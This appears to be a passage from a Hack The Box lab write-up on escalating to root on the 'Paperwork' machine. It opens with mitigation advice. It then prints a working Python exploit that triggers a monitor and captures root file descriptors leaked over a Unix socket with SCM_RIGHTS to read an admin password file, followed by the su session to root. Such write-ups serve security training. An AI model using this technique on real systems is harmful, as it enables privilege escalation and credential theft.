- Never pass `SCM_RIGHTS` for descriptors opened with elevated privileges to a socket reachable by lower-privileged principals.
- If a "lockdown" evidence bundle is needed, copy file contents into a sanitized buffer/temp file with restrictive ownership instead of duplicating the live root fd.
- Do not key intrusion-detection triggers off a file the monitored/untrusted user can write to.
- Restrict `mgmt.sock` to a dedicated group with no overlap with the accounts it is meant to be monitoring.

Run the exploit.py and get the password

```bash
archivist@paperwork:~$ echo '#!/usr/bin/env python3
import socket, array, os

SOCK_PATH = "/run/paperwork/mgmt.sock"
LOG_PATH  = "/home/archivist/printer/logs/commands.log"

# 1. Tự trigger "malice" detection trên file log mình sở hữu
with open(LOG_PATH, "w") as f:
    f.write("FSQUERY\n")

# 2. Connect vào mgmt socket, nhận ancillary data (SCM_RIGHTS)
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK_PATH)

fds = array.array("i")
fd_size = fds.itemsize
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_LEN(2 * fd_size))

for cmsg_level, cmsg_type, cmsg_data in ancdata:
    if cmsg_level == socket.SOL_SOCKET and cmsg_type == socket.SCM_RIGHTS:
        fds.frombytes(cmsg_data[:2 * fd_size])

print("[*] server msg:", msg)
print("[*] leaked fds:", list(fds))   # [log_fd, admin_fd] theo thứ tự trong array.array gốc

log_fd, admin_fd = fds

# 3. Đọc trực tiếp nội dung file root-only qua fd bị leak
data = os.pread(admin_fd, 4096, 0)
print("[+] /etc/paperwork/admin_pins.conf ->\n", data.decode())

os.close(log_fd)
os.close(admin_fd)
s.close()' > exploit.py
archivist@paperwork:~$ python3 exploit.py
[*] server msg: b'ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.'
[*] leaked fds: [4, 5]
[+] /etc/paperwork/admin_pins.conf ->
 ADMIN_PASSWORD=xxxxxxxxxxxxxxxxxxxxx
archivist@paperwork:~$
```

Switch user to root and get the flag

![](/assets/img/hack-the-box-machine-season-11-paperwork-easy-linux/hack-the-box-machine-season-11-paperwork-easy-linux-202022d2a354c240fe6824eac55053fd.png)

```bash
archivist@paperwork:~$ su root
Password:

su: Authentication failure
archivist@paperwork:~$
archivist@paperwork:~$ su root
Password:
root@paperwork:/home/archivist# cat /root/root.txt
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
root@paperwork:/home/archivist#
```
